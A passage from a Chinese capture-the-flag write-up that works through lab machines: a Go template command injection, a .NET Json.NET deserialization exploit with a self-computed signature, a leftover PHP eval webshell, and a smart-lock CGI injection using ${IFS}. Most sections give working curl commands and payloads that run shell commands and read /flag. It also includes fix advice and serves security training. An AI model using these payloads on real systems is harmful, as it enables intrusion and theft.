```go
var wmPattern = regexp.MustCompile(`^[\p{Han}a-zA-Z0-9 ]{1,32}$`)
```

而 `/api/templates/preview` 直接调用 `render.ExecuteNotification`——**同一个 sink，两个入口，只有其中一个做了校验**。`internal/config/config.go` 里还留着一个字段：

```go
PostRenderHook string `json:"post_render_hook"`
```

`README` 说导出管线不开源、`app.json` 不随包发布，两条线索合起来就是：导出时会执行配置里的 hook，也就是 shell 命令的落点。

### 3. 验证：模板确实调得到 Snapshot

先用正常变量确认模板在服务端执行：

```bash
curl -sS --interface 10.0.0.180 -b cj.txt \
  --data-urlencode 'body={{.UserName}}/{{.Dept}}/{{.ReportTitle}}' \
  --data 'report=ops-weekly' \
  http://26.112.1.66:8080/api/templates/preview
```

```json
{"ok":true,"output":"ops/运维部/运维周报（11月第4周）"}
```

再调方法：

```bash
curl -sS --interface 10.0.0.180 -b cj.txt \
  --data-urlencode 'body={{.Snapshot "ops-weekly" "probe1"}}' \
  --data 'report=ops-weekly' \
  http://26.112.1.66:8080/api/templates/preview
```

```json
{"ok":true,"output":"/tmp/snapshot-1795748340948972012.html"}
```

注意回显只有快照路径，**命令输出不会返回**，后面要靠落盘回读。

### 4. 计时确认命令注入

不看缺失的 export 实现，直接用时间差判断水印是不是进了 shell。四种语法各测一次：

```bash
for p in 'probe2' 'a;sleep 4' 'a$(sleep 4)' 'a`sleep 4`' 'a|sleep 4'; do
  curl -sS -m 20 --interface 10.0.0.180 -b cj.txt \
    --data-urlencode "body={{.Snapshot \"ops-weekly\" \"$p\"}}" \
    --data 'report=ops-weekly' -o /dev/null \
    -w "$p %{time_total}s\n" \
    http://26.112.1.66:8080/api/templates/preview
done
```

```
probe2        0.094s
a;sleep 4     4.095s
a$(sleep 4)   4.050s
a`sleep 4`    4.050s
a|sleep 4     4.088s
```

四种都被解释执行，说明水印被拼进 `/bin/sh -c` 的命令串，没有经过任何转义。`sanitize.Watermark` 的那条正则，在预览入口根本没有被调用。

### 5. 回显与 flag：借 `web/static` 落盘

`Snapshot` 只返回路径，所以把命令输出重定向到静态目录，再从 `/static/` 取回。进程 cwd 是 `/app`，`web/static` 就是站点静态根：

```bash
curl -sS --interface 10.0.0.180 -b cj.txt \
  --data-urlencode 'body={{.Snapshot "ops-weekly" "a;id > web/static/o.txt 2>&1"}}' \
  --data 'report=ops-weekly' \
  http://26.112.1.66:8080/api/templates/preview
curl -sS --interface 10.0.0.180 http://26.112.1.66:8080/static/o.txt
```

```
uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),...
```

命令直接以 **root** 执行。定位目标文件：

```bash
curl -sS --interface 10.0.0.180 -b cj.txt \
  --data-urlencode 'body={{.Snapshot "ops-weekly" "a;ls -la /flag* > web/static/ls.txt 2>&1"}}' \
  --data 'report=ops-weekly' \
  http://26.112.1.66:8080/api/templates/preview
curl -sS --interface 10.0.0.180 http://26.112.1.66:8080/static/ls.txt
```

```
-rw-r--r--    1 root     root            42 Nov 26 09:33 /flag
```

```bash
curl -sS --interface 10.0.0.180 -b cj.txt \
  --data-urlencode 'body={{.Snapshot "ops-weekly" "a;cat /flag > web/static/f.txt 2>&1"}}' \
  --data 'report=ops-weekly' \
  http://26.112.1.66:8080/api/templates/preview
curl -sS --interface 10.0.0.180 http://26.112.1.66:8080/static/f.txt
```

```
flag{89d355c7-9276-3e1e-63cd-224b483efceb}
```

### 收尾：这题考什么

一句话：**源码给了口令，模板给了方法调用，导出管线把水印拼进了 shell。**

- 有源码的题先画“危险 sink 图”（`eval`、`exec`、模板渲染、文件写入），再找哪些入口能到达它们；
- `text/template` 能调用上下文上的任何导出方法，只要方法有副作用（导出、发信、写文件），用户模板就是执行面；
- 校验做在路由层而不是 sink 层，新增一个调用点就等于绕过；审计要沿着函数找，而不是只读已知路由；
- 命令注入的回显可以借 Web 可写目录落盘再读，不必反弹 shell。

修复建议：不要用字符串拼 shell 命令，hook 改成 `exec.Command` + 参数数组；水印校验下沉到 `export.Snapshot` 入口，任何调用点都过一遍；模板只渲染固定模板或纯只读数据结构，不要把带副作用的方法暴露给用户模板；口令不要硬编码，Web 容器不要以 root 运行。

### 附录 D：踩过的坑

**坑 0 · 以为 `sanitize` 覆盖了所有导出。**
`/export` 的水印正则确实挡住了 `;`、`$()`、反引号，但 `/api/templates/preview` 是同一 sink 的第二个入口，直接调 `ExecuteNotification`。结论：过滤要审“到 sink 的所有路径”，不是审一条路由。

**坑 1 · Snapshot 没有回显。**
返回值是 `/tmp/snapshot-*.html`，不是命令输出；改用 `> web/static/x.txt` 落盘。cwd 是 `/app`，相对路径 `web/static` 与 `/app/web/static` 等价。

**坑 2 · 写错路径也会看到 200。**
一度把输出写到 `/opt/hzreport/web/static/o.txt`，该次导出直接返回“导出失败”，但 `/static/o.txt` 仍然 200——内容是上一次写入的旧值。结论：落盘后用唯一文件名或先删旧文件，再判断这次是否成功。

**坑 3 · 手工拼模板会踩引号。**
`body` 里有 `{{}}`、引号、分号、`$`，必须整段 `--data-urlencode 'body=...'` 发送；拼 URL 参数时 `$()` 会被本地 shell 先展开。

**坑 4 · 环境随时会被平台回收。**
拿到 flag 后想再抓 `configs/app.json`，靶机已经不可达（网关仍通）。结论：边打边留证据，别把“补输出”留到最后。

---

## 第五台：月报管理平台（26.112.1.67:8080）

> **题目**：请下载附件分析并对月报管理平台（http://26.112.1.67:8080）进行渗透并获取 flag。测试账号：`demo / demo@2024`（登录页已标注）。运行环境：Linux。目标：获取受保护密钥文件完整内容并提交。附件：`monthlyreport-v2.4.1.zip`。

第五台给了完整源码和一个演示账号。站点只有登录、报表列表、模板导入、渲染产物四个功能，没有上传、没有 SQL、没有模板渲染；真正的入口是 `/api/reports/import`——它用 Newtonsoft.Json 的 `TypeNameHandling.Auto` 反序列化请求体，而 `ReportCore` 里恰好有一个带 `[OnDeserialized]` 回调的 `RenderPipeline`。回调要求 `Owner` 等于当前进程用户名、`Signature` 等于各步骤类型名的 SHA256，两者都能从源码里直接算出来。签名通过后，`ScriptedSourceStep` 把 `Command` 拼进 `/bin/sh -c`，以 `app` 用户执行，输出落到 `/app/exports`，再从 `/api/exports/{file}` 取回。题目说的“受保护密钥文件”就是根目录的 `/flag`。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.67:8080`（月报管理平台） |
| 系统 | Debian 容器，.NET 6（ASP.NET Core），`app` 用户，监听 8080 |
| 初始凭据 | `demo / demo@2024`（登录页标注） |
| 入口 | `/api/reports/import` 的 JSON 反序列化 |
| 关键点 | `TypeNameHandling.Auto`、宽松 binder、`[OnDeserialized]` 副作用、自算签名、exports 目录当回显 |

### 1. 源码：三个文件串成一条链

附件解压就是可执行目录加 Dockerfile：

```
app/MonthlyReport.dll
app/ReportCore.dll
app/Newtonsoft.Json.dll
app/appsettings.json
app/wwwroot/
Dockerfile
docker-compose.yml
```

.NET 程序先反编译再读。本机用 `ilspycmd`：

```bash
dotnet tool install ilspycmd --tool-path ./tools
cmd //c "tools\\ilspycmd.cmd -o decompiled -p app\\MonthlyReport.dll"
cmd //c "tools\\ilspycmd.cmd -o decompiled_core -p app\\ReportCore.dll"
```

`Dockerfile` 决定了后面 `Owner` 填什么：

```dockerfile
FROM mcr.microsoft.com/dotnet/aspnet:6.0
RUN useradd -r -M -d /app app \
    && mkdir -p /app/exports \
    && chown -R app:app /app/exports
USER app
ENV ASPNETCORE_URLS=http://0.0.0.0:8080
ENTRYPOINT ["dotnet", "MonthlyReport.dll"]
```

`Program.cs` 里，模板导入的解析器配置是：

```csharp
JsonSerializerSettings importJsonSettings = new JsonSerializerSettings
{
    TypeNameHandling = TypeNameHandling.Auto,
    SerializationBinder = new PlatformTypesOnlyBinder(),
    MaxDepth = 64
};
...
importRequest = JsonConvert.DeserializeObject<ImportRequest>(value, importJsonSettings);
```

`ImportRequest` 的 `Settings` 声明为 `object`，`TypeNameHandling.Auto` 会在 JSON 出现 `$type` 时按类型实例化。binder 只做前缀判断：

```csharp
private static readonly string[] AllowedPrefixes = { "System.", "ReportCore.", "MonthlyReport." };

public Type BindToType(string assemblyName, string typeName)
{
    if (typeName == null || !AllowedPrefixes.Any(p => typeName.StartsWith(p, StringComparison.Ordinal)))
        throw new TemplatePolicyException(typeName ?? "");
    return Type.GetType(typeName + ", " + assemblyName, throwOnError: false) ?? Type.GetType(typeName, throwOnError: false);
}
```

`ReportCore.dll` 里有两个类把这条链闭合：

```csharp
public class RenderPipeline
{
    public IRenderStep[] Steps { get; set; }
    public string Signature { get; set; }
    public string Owner { get; set; }
    public string ExportRoot { get; set; } = "/app/exports";

    [OnDeserialized]
    private void OnDeserialized(StreamingContext context)
    {
        if (Steps == null || Steps.Length == 0 || !string.Equals(Owner, Environment.UserName, StringComparison.Ordinal))
            return;
        string s = string.Join("|", Steps.Select(step => step.GetType().FullName));
        using SHA256 sha = SHA256.Create();
        if (string.Equals(Convert.ToHexString(sha.ComputeHash(Encoding.UTF8.GetBytes(s))).ToLowerInvariant(), Signature, StringComparison.Ordinal))
            foreach (IRenderStep step in Steps) step.Execute(this);
    }
}
```

```csharp
public class ScriptedSourceStep : IRenderStep
{
    public string Command { get; set; }
    public string OutputFile { get; set; }
    public int TimeoutSeconds { get; set; } = 15;

    public void Execute(RenderPipeline pipeline)
    {
        Directory.CreateDirectory(pipeline.ExportRoot);
        string text = Path.Combine(pipeline.ExportRoot, OutputFile);
        using Process process = Process.Start(new ProcessStartInfo("/bin/sh",
            "-c \"" + Command + " > '" + text + "' 2>&1\"") { UseShellExecute = false });
        if (process != null && !process.WaitForExit(TimeoutSeconds * 1000)) process.Kill();
    }
}
```

三个判断：

- 反序列化本身就会触发 `[OnDeserialized]`，不需要等业务代码调用 `Execute`；
- `Owner` 必须是进程用户名。容器里是 `app`，后面 `Owner=app` 的载荷确实执行了，等于反证了进程身份；
- `Signature` 没有密钥，只是步骤类型全名的 SHA256，单步时就是 `sha256("ReportCore.Pipeline.ScriptedSourceStep")`。

### 2. 构造载荷：签名自己算

```bash
python3 -c "import hashlib;print(hashlib.sha256(b'ReportCore.Pipeline.ScriptedSourceStep').hexdigest())"
```

```
4b0c3cab369d5078b607363dcf3d8c3358e921eaacd54fe5e0cc5971f3f0045e
```

`$type` 写成“类型全名, 程序集名”的形式；外层 `Settings` 用 `RenderPipeline`，`Steps` 里放 `ScriptedSourceStep`。第一次侦察用的载荷：

```json
{
  "name": "pwn",
  "settings": {
    "$type": "ReportCore.Pipeline.RenderPipeline, ReportCore",
    "Steps": [
      {
        "$type": "ReportCore.Pipeline.ScriptedSourceStep, ReportCore",
        "Name": "s",
        "Command": "id; whoami; uname -a; echo ---ROOT---; ls -la /; echo ---APP---; ls -la /app; echo ---EXPORTS---; ls -la /app/exports; echo ---FIND---; find / -maxdepth 4 -iname '*key*' -o -maxdepth 4 -iname '*flag*' 2>/dev/null",
        "OutputFile": "recon.png",
        "TimeoutSeconds": 20
      }
    ],
    "Owner": "app",
    "Signature": "4b0c3cab369d5078b607363dcf3d8c3358e921eaacd54fe5e0cc5971f3f0045e",
    "ExportRoot": "/app/exports"
  }
}
```

先登录拿会话：

```bash
curl -sS --interface 10.0.0.180 -c cookies.txt \
  -X POST http://26.112.1.67:8080/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"demo","password":"demo@2024"}'
```

```json
{"ok":true,"username":"demo","displayName":"演示用户"}
```

再提交载荷：

```bash
curl -sS --interface 10.0.0.180 -b cookies.txt \
  -X POST http://26.112.1.67:8080/api/reports/import \
  -H 'Content-Type: application/json' --data-binary @payload.json
```

```json
{"ok":true,"code":"OK0201","message":"模板已保存为草稿（包含暂不支持的高级节点）"}
```

`OK0201` 是**误导性回显**：业务分支只处理 `Settings is JObject` 的普通模板；此时 `Settings` 已经被反序列化成 `RenderPipeline`，所以走“高级节点”分支。命令执行在反序列化阶段就完成了，接口文案不代表失败。

### 3. 回读：exports 目录就是回显通道

产物清单里直接能看到新文件：

```bash
curl -sS --interface 10.0.0.180 -b cookies.txt http://26.112.1.67:8080/api/exports
```

```json
{"files":["recon.png"]}
```

下载接口有扩展名白名单，`OutputFile` 用 `.png` / `.pdf` 即可：

```
^[A-Za-z0-9._-]+\.(png|pdf)$
```

```bash
curl -sS --interface 10.0.0.180 -b cookies.txt \
  http://26.112.1.67:8080/api/exports/recon.png -o recon.out
```

第一次的 `recon.png` 里只有 `find` 的输出（截取）：

```
/usr/share/doc/debian-archive-keyring
/usr/share/doc/libkeyutils1
/usr/share/keyrings/debian-archive-keyring.gpg
/usr/bin/apt-key
/proc/keys
/proc/key-users
/sys/module/keyboard
find: '/root': Permission denied
/flag
```

原因在 `ScriptedSourceStep` 的拼接方式：`Command` 整段塞进 `sh -c "Command > 'file' 2>&1"`，重定向只作用于**最后一条命令**。前面的 `id`、`whoami`、`ls` 输出都进了服务端 stdout，只有末尾的 `find` 落盘。要把一组命令一起重定向，得用 `{ ...; }` 包起来（或在命令内部自己 `exec > file`）。顺带一提，`find` 已经报出 `/flag`，`/root` 不可读但不影响。

### 4. flag：`/flag` 直接可读

把 `Command` 换成 `cat /flag`、`OutputFile` 换成 `flag.png`，重新提交一次。响应仍然是 `OK0201`：

```json
{"ok":true,"code":"OK0201","message":"模板已保存为草稿（包含暂不支持的高级节点）"}
```

从 exports 取回：

```bash
curl -sS --interface 10.0.0.180 -b cookies.txt \
  http://26.112.1.67:8080/api/exports/flag.png
```

```
flag{5fd39191-d4a8-0402-27cf-82dc7b3907ba}
```

到这里结束：进程用户就是 `app`，`/flag` 没有额外权限门槛，不需要容器逃逸或提权。

### 收尾：这题考什么

一句话：**`TypeNameHandling.Auto` 把 JSON 变成对象图，`[OnDeserialized]` 把对象图变成代码执行，签名只是装饰。**

- .NET 题看到 `TypeNameHandling.Auto/All`、`SerializationBinder`、`$type`，先按反序列化 RCE 处理；binder 的前缀白名单不是安全边界，要看白名单命名空间里有哪些可实例化、带副作用的类型；
- 审计重点不是路由，而是**反序列化回调**：`[OnDeserialized]`、`[OnDeserializing]`、`ISerializable`、属性 setter，以及 `Process.Start` / `File.WriteAllBytes` 这类 sink；
- “签名校验”如果没有密钥参与（只对类型名或公开字段做哈希），等于没有校验，把算法照抄一遍即可；
- 命令执行没有回显时，找业务自己的文件通道：本题是 `ExportRoot` + `/api/exports/{file}`，落盘再下载，比反弹 shell 稳。

修复建议：不要对不可信输入使用 `TypeNameHandling.Auto/All`；必须用类型白名单时按完整类型名而不是前缀，且不要把带 `Process.Start`、文件写入的类型放进白名单；签名密钥必须服务端保管，且覆盖内容而不只是类型名；模板导入只接受纯数据结构（`JObject` + 显式映射），不要直接反序列化到业务对象。

### 附录 E：踩过的坑

**坑 0 · `OK0201` 不代表没打通。**
接口返回“模板已保存为草稿（包含暂不支持的高级节点）”，看起来像被策略拦截；实际上 `Settings` 已经不是 `JObject`，业务分支根本没进，命令在反序列化时执行完了。判断标准是 exports 目录有没有新文件，不是接口文案。

**坑 1 · 重定向只作用于最后一条命令。**
`Command` 里写 `id; whoami; ...; find ...`，拼出来的是 `sh -c "id; whoami; ...; find ... > 'out.png' 2>&1"`，只有 `find` 的输出进了文件。要看全部输出就把命令包成 `{ ...; }`，或者分多次执行。

**坑 2 · `Owner` 必须等于进程用户名。**
`OnDeserialized` 里先比较 `Owner == Environment.UserName`。容器是 `USER app`，所以填 `app`；填 `root` 或留空都会静默返回，不报错、不落文件。

**坑 3 · `$type` 要带程序集名。**
只写 `ReportCore.Pipeline.RenderPipeline` 时 `Type.GetType` 可能解析不到；写成 `ReportCore.Pipeline.RenderPipeline, ReportCore` 最稳。

**坑 4 · 下载白名单只认 `.png` / `.pdf`。**
`/api/exports/{file}` 的正则是 `^[A-Za-z0-9._-]+\.(png|pdf)$`，输出文件名别用 `.txt`；`ScriptedSourceStep` 本身不校验扩展名，卡住的只是下载这一步。

**坑 5 · 环境随时会被回收。**
拿到 flag 后再复测，`26.112.1.67:8080` 已经超时（实验网关仍通）。边打边留输出，别把补证据留到最后。

---

## 第六台：FluxEdge CDN 官网（26.112.1.63）

> **题目**：请对 CDN 加速服务商「FluxEdge」的官网 http://26.112.1.63 进行黑盒评估，尝试获取服务器权限，找到并提交 flag 文件内容。

这台和前面几台反过来：首页是真的静态官网，没有登录、没有接口、没有上传点；真正能打的入口是别人留下的——官网 `uploads` 按天分目录存素材，其中 10 月 11 日那天的目录里混着一个 webshell。整条链只有两步：找到目录里的 `.php`，POST 一条 `system()`。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.63`（FluxEdge CDN） |
| 系统 | Debian 容器，Apache 2.4.68 + PHP 8.2.34，ThinkPHP 8.1.4 |
| 初始凭据 | 无 |
| 入口 | `/uploads/20261011/<md5>.php` 遗留 webshell |
| 关键点 | uploads 自动索引 + 日期目录枚举、`eval($_POST['cmd'])` 命令执行 |

### 1. 侦察：只剩 80 的 CDN 官网

先按固定姿势绑源地址访问：

```bash
curl -sS --interface 10.0.0.180 -i http://26.112.1.63/
```

```
HTTP/1.1 200 OK
Server: Apache/2.4.68 (Debian)
X-Powered-By: PHP/8.2.34
Content-Type: text/html; charset=utf-8

<!--
  Hacked by Anonymous.
  We told you we do not forgive. Your notice is still online, read it before it expires:
  /uploads/20261125/7fd80bf00adf2acc821a011917246e89.txt
-->
...
<title>FluxEdge CDN — 全球边缘加速网络 | 280+ 节点 · 3Tbps DDoS 防护</title>
```

首页是一张完整的营销单页（产品能力 / 定价 / 全球节点），唯一露出来的是 HTML 注释里的勒索信路径。信里是 11 月 21 日入侵、AES-256-CTR、0.01 BTC、victim ID `FE-2026-88C4D1` 之类的剧情，不是漏洞。

全端口扫描（脚本绑定源地址；nmap 在这个环境里不可用，见附录 F 坑 1）只有 80：

```
OPEN 80
done [80]
```

`/uploads/` 根目录会跳到 `/`（里面有个 `index.html` 做重定向），但日期子目录就是 Apache 自动索引：

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.63/uploads/20261125/
```

```
Index of /uploads/20261125
0c2e5b1e3ce78f613c588a91b502acc2.png  2026-11-25 00:05   38K
...
7fd80bf00adf2acc821a011917246e89.txt   2026-11-24 19:16  1.7K
...
Apache/2.4.68 (Debian) Server at 26.112.1.63 Port 80
```

图片每天一批，命名全是 32 位 hash，像是 CMS 的日常素材。`robots.txt` 是空的 `Disallow:`，`/static/` 只返回 403（目录存在但关掉了 listing）。

### 2. 排除法：ThinkPHP 8.1.4 的假入口

访问不存在的路径，返回 6.8 KB 的 ThinkPHP 错误页，底部直接写版本：

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.63/nope
```

```
系统发生错误
页面错误！请稍后再试～
ThinkPHP V8.1.4
```

看到 TP8.1.4 + 上传目录，很容易往“隐藏路由反序列化”上想（比如 NullHalo 的 `/think` + base64 serialize）。实际把这条路全部走死：

- `GET /think`、`/think/hello`、`/index.php?s=/think` 全是 404；
- raft-small / raft-medium 共 3 万个目录名、1 万个文件名扫根路径，只有 `index`、`static`、`uploads`、`server-status`；
- 用 `Host: fluxedge.com`、`admin.fluxedge.net` 等十几个域名试 vhost，返回内容的 MD5 全部一样；
- `OPTIONS` 对任意路径都回 `Allow: GET, POST, PUT, DELETE`，不能拿来当路由探针；
- 按 NullHalo 的 POP 链（`ResourceRegister` → `HasOne` → `Pivot` → `Php::display`）对 `/index/index` 的 `data` 参数打了一发，响应仍是首页，没有任何命令回显。

路由行为也很怪：

| 请求 | 结果 |
| --- | --- |
| `GET /` | 200 首页 |
| `GET /index/任意/深度` | 200 首页 |
| `POST /index/index` | 200 首页 |
| `POST /index/<其他>` | 404 |

也就是说 `index` 控制器只有一个固定动作，单个 `data` 参数没有任何 sink；继续在应用层耗没有意义，回到文件层面。

### 3. 突破：uploads 日期目录里的遗留 webshell

按天枚举 `/uploads/YYYYMMDD/`，覆盖前后两个月。绝大多数日期是空目录（6347 字节的自动索引），只有两天非空：

- `20261125`：官网素材 + 勒索信（正常内容）；
- `20261011`：23 张图片，外加一个 `.php`。

```bash
curl -sS --interface 10.0.0.180 http://26.112.1.63/uploads/20261011/ | grep -oE 'href="[^"]+"'
```

```
...
/fbde4c2ae634276f6b348afe08e2c3a1.php
```

直接访问，GET 会报一个很关键的 warning：

```bash
curl -sS --interface 10.0.0.180 \
  "http://26.112.1.63/uploads/20261011/fbde4c2ae634276f6b348afe08e2c3a1.php"
```

```
<br />
<b>Warning</b>:  Undefined array key "cmd" in <b>/var/www/html/public/uploads/20261011/fbde4c2ae634276f6b348afe08e2c3a1.php</b> on line <b>1</b><br />
```

两个信息：绝对路径落在 `public/uploads/` 下，说明 `uploads` 就在 Web 根目录里；代码在第一行直接取了一个 `cmd` 键。换成 POST，报错变成 `eval()'d code`：

```bash
curl -sS --interface 10.0.0.180 -X POST \
  --data 'cmd=id' \
  "http://26.112.1.63/uploads/20261011/fbde4c2ae634276f6b348afe08e2c3a1.php"
```

```
<b>Parse error</b>:  syntax error, unexpected end of file in
<b>/var/www/html/public/uploads/20261011/fbde4c2ae634276f6b348afe08e2c3a1.php(1) : eval()'d code</b> on line <b>1</b>
```

`eval($_POST['cmd'])` 确认。GET 没定义键、POST 把内容当 PHP 代码解析，是这类一句话木马的典型指纹。

### 4. 命令执行与 flag

POST 合法 PHP 语句：

```bash
curl -sS --interface 10.0.0.180 -X POST \
  --data-urlencode 'cmd=system("id");' \
  "http://26.112.1.63/uploads/20261011/fbde4c2ae634276f6b348afe08e2c3a1.php"
```

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

列根目录：

```bash
--data-urlencode 'cmd=system("ls -la /");'
```

```
-rw-r--r--    1 root  root    42 Nov 26 09:32 flag.txt
```

读取：

```bash
--data-urlencode 'cmd=system("cat /flag.txt");'
```

```
flag{a26e07b2-9871-4258-bc3e-d2ded1f8483a}
```

再读一次确认不是一次性诱饵：

```
$ base64 -d <<< ZmxhZ3thMjZlMDdiMi05ODcxLTQyNTgtYmMzZS1kMmRlZDFmODQ4M2F9
flag{a26e07b2-9871-4258-bc3e-d2ded1f8483a}
```

顺手确认容器与应用结构：`/var/www/html` 就是 TP 项目根（`app`、`config`、`route`、`view`、`vendor`、`public`），Web 根在 `public/`，所以上传的文件天然可执行，不需要 `.htaccess` 之类的转发技巧。

```
Linux dbe19160aaf5 7.0.0-44-generic ... x86_64 GNU/Linux
```

### 收尾：这题考什么

一句话：**官网是诱饵，真正入口是别人留在 uploads 里的 webshell；版本指纹只是噪声。**

- 上传目录 + 自动索引是“捡漏题”的第一现场：先枚举目录，再枚举日期，最后枚举文件类型；不要只盯最新一天的素材。
- TP 的版本号不等于漏洞。看到 `ThinkPHP V8.1.4` 先别套 `/think`，本例从路由到参数都没有反序列化 sink，继续耗只会浪费时间。
- 判断 eval 木马看两种报错：GET → `Undefined array key`，POST → `eval()'d code` 的 parse error。命中后直接构造合法 PHP 语句，不要拿 shell 语法去试。
- 修复建议：`uploads` 目录关闭 PHP 解析（`php_admin_flag engine off` 或独立静态站点）、关闭 autoindex、上传文件重命名并做扩展名/内容双重校验、定期扫描 Web 目录里的可执行文件。

### 附录 F：踩过的坑

**坑 0 · 默认路由又把流量带去了 Wi-Fi。**
直接 `curl 26.112.1.63` 是超时，`ping` 也不通；必须 `--interface 10.0.0.180` 才会走实验网关。判断标准是响应头里出现目标机自己的 `Server: Apache`，而不是超时。

**坑 1 · nmap / gobuster 不能绑源地址。**
nmap `-sT` 和 gobuster 都没有 source-bind 选项，直连会走默认路由。做法是写一个十几行的 TCP 转发（监听 `127.0.0.1:8081` → `26.112.1.63:80`，出口 `source_address=('10.0.0.180',0)`），再把 gobuster 指向本地端口；全端口扫描则直接用 Python socket 绑定源地址。

**坑 2 · `GET /index/<任意>` 都返回首页，不能拿状态码判断路由。**
`GET /index/a/b/c` 也是 200；只有 POST 才能区分真实动作（`POST /index/index` 200，其余 404）。用 GET 扫控制器会得到满屏 200 的假阳性。

**坑 3 · 别把 TP 版本号当漏洞编号。**
`/think`、base64 serialize、POP 链在本例全部无效；`data` 参数打进去只有首页。版本指纹只能用来选字典，不能替代入口判断。

**坑 4 · 只看最新日期目录会漏掉 webshell。**
`uploads` 从 10 月 1 日就开始按天建目录，非空的只有 `20261011` 和 `20261125`。要按日期范围批量探测，不能只翻当天。

**坑 5 · 同网段还有别的考核机。**
`.65:8080`（快递查询）、`.67:8080`、`.68:8000`（Flask 海报站）都在同一 /24 里，属于其他题/其他实例；只打题目给的 `.63`，别误伤。

---

## 第七台：智能门锁 Web 管理面（26.112.1.69）

> **题目**：基于前期远程取证和 ZK 系统使用的成果，现已确定张某为重大嫌疑人。通过技术手段持续盯控，已知上线的为张某公司的工作电脑，其家中可能还有一台专用笔记本电脑；为进一步收集和巩固证据，ZCY 通过张某的社交软件得知几天后他将和朋友外出聚餐，于是制定方案对其家中进行抵近侦察。通过踩点摸排，发现张某家门使用了一款智能门锁，并且安装有独立摄像头。现在通过密码爆破的方法进入到张某家中的 WIFI 内网，也已获取到智能门锁和摄像头的固件以及设备在内网中的 IP。请先分析智能门锁（http://26.112.1.69/cgi-bin/register.cgi）的固件漏洞并获取 flag。

现场取证阶段的第一条线。门锁和摄像头都在张某家的内网里，固件和设备 IP 已经拿到，门锁这台的 Web 面是 `http://26.112.1.69/cgi-bin/register.cgi`，随题给了一个 715 KB 的 `register.cgi`。原则还是那句：固件到手先逆，不要拿黑盒 fuzz 碰运气。

| 项目 | 内容 |
| --- | --- |
| 目标 | `26.112.1.69`（智能门锁 Web 管理面） |
| 服务 | Linux 容器，lighttpd/1.4.64，CGI 以 `lighttpd`（uid=100）运行 |
| 初始凭据 | 无 |
| 入口 | `/cgi-bin/register.cgi?name=&passhash=` |
| 关键点 | 静态 stripped CGI 逆向、`QUERY_STRING` 不做 URL 解码、`name` 拼进 `system()`、`${IFS}` 无空格注入 |

### 1. 固件先看类型：715 KB 的静态 CGI

```bash
file register.cgi
```

```
register.cgi: ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
statically linked, BuildID[sha1]=578853db0b959faa7b1ec7c7ccf798ae9c7146be,
for GNU/Linux 4.4.0, stripped
```

`readelf -S` 显示 `.text` 只有 0x7e88d、`.rodata` 0x1be94，符号表被剥掉，但字符串还在。直接把 `.rodata` 单独 dump 出来做 `strings`，比全文件扫干净得多：

```bash
objcopy --dump-section .rodata=rodata.bin register.cgi
strings -n 4 rodata.bin | head -20
```

```
Content-Type:text/html
<html>
<head><title>User Register</title></head>
<body><br>
</p>
</body>
</html>
Username or password is empty
Invalid password hash format
/var/www/localhost/data/%s
User %s already exists
echo %s > %s
Failed to create user file
User %s registered successfully
QUERY_STRING
name
passhash
```

业务逻辑基本被字符串交代完了：读 `QUERY_STRING`、取 `name`/`passhash`、写用户文件，而且写文件用的是 `echo %s > %s` —— 这是 `system()` 的典型形状。先记三个点：路径模板是 `/var/www/localhost/data/%s`、存在性检查的提示文案、以及那个 `echo` 重定向。

### 2. 逆 register_user：谁进了 shell

`main`（0x4030f2）的调用顺序：

```
getenv("QUERY_STRING")
strdup
split('&')            ; 只按 & 切分，没有 urldecode
get_param("name")
get_param("passhash")
打印 HTML 头
register_user(name, passhash)   ; 0x402ecb
打印 HTML 尾
```

`register_user` 还原出来是这样：

```c
if (!name || !passhash)  { puts("Username or password is empty"); return; }
if (strlen(passhash) != 16) { puts("Invalid password hash format"); return; }
for (i = 0; i < 16; i++) {
    c = passhash[i];
    if (!((c > '/' && c <= '9') || (c > '`' && c <= 'z')))   // 只允许 0-9 a-z
        { puts("Invalid password hash format"); return; }
}

snprintf(path, 0x100, "/var/www/localhost/data/%s", name);   // name 未过滤
if (access(path, F_OK) == 0) { printf("User %s already exists", name); return; }

snprintf(cmd, 0x200, "echo %s > %s", passhash, path);
if (system(cmd) != 0) { puts("Failed to create user file"); return; }
printf("User %s registered successfully", name);
```

关键判断只有一句：**校验只做在 `passhash` 上，`name` 一个字符都没过滤，而 `name` 同时出现在 `path` 和最终的 shell 命令里**。`passhash` 的 16 字节白名单把 `;`、空格、`$` 全挡了，但 `path` 里的 `%s` 是 `name`，等于把命令串的控制权交给了另一个参数。

另外两个细节顺手排除：`snprintf` 有长度上限（0x100 / 0x200），不是栈溢出题；函数开了 canary，别往溢出方向浪费时间。

### 3. 打进去：两个"没有"决定了 payload 写法

先确认服务面：

```bash
curl -s -i --interface 10.0.0.180 'http://26.112.1.69/cgi-bin/register.cgi'
```

```
HTTP/1.1 200 OK
Content-Type: text/html
Server: lighttpd/1.4.64

<p>
Username or password is empty
</p>
```

正常注册一次，确认业务闭环：

```bash
curl -s --interface 10.0.0.180 \
  'http://26.112.1.69/cgi-bin/register.cgi?name=testuser&passhash=0123456789abcdef'
```

```
User testuser registered successfully
```

然后注入。两个约束都来自上面的反汇编：

1. **`QUERY_STRING` 没有被 URL 解码**。`main` 里只有 `strdup` → `split('&')` → `get_param`，没有 `%XX` 处理，所以 `%3B` 只会变成字面上的三个字符，必须发原始分号；
2. **HTTP 请求行里不能有空格**，shell 里用 `${IFS}` 代替。

```bash
curl -s --interface 10.0.0.180 \
  'http://26.112.1.69/cgi-bin/register.cgi?name=x;id&passhash=0123456789abcdef'
```

```
uid=100(lighttpd) gid=101(lighttpd) groups=82(www-data),101(lighttpd),101(lighttpd)
User x;id registered successfully
```

注入成立。`system()` 直接继承 CGI 的 stdout，命令输出就落在响应体里，自带回显，不需要外带通道。顺手看文件系统：

```bash
curl -s --interface 10.0.0.180 \
  'http://26.112.1.69/cgi-bin/register.cgi?name=a;ls${IFS}-la${IFS}/&passhash=0123456789abcdef'
```

```
dr-xr-xr-x    1 root     root          4096 Nov 26 09:33 .
-rw-r--r--    1 root     root            42 Nov 26 09:33 flag
drwx------    2 root     root          4096 May 23  2022 root
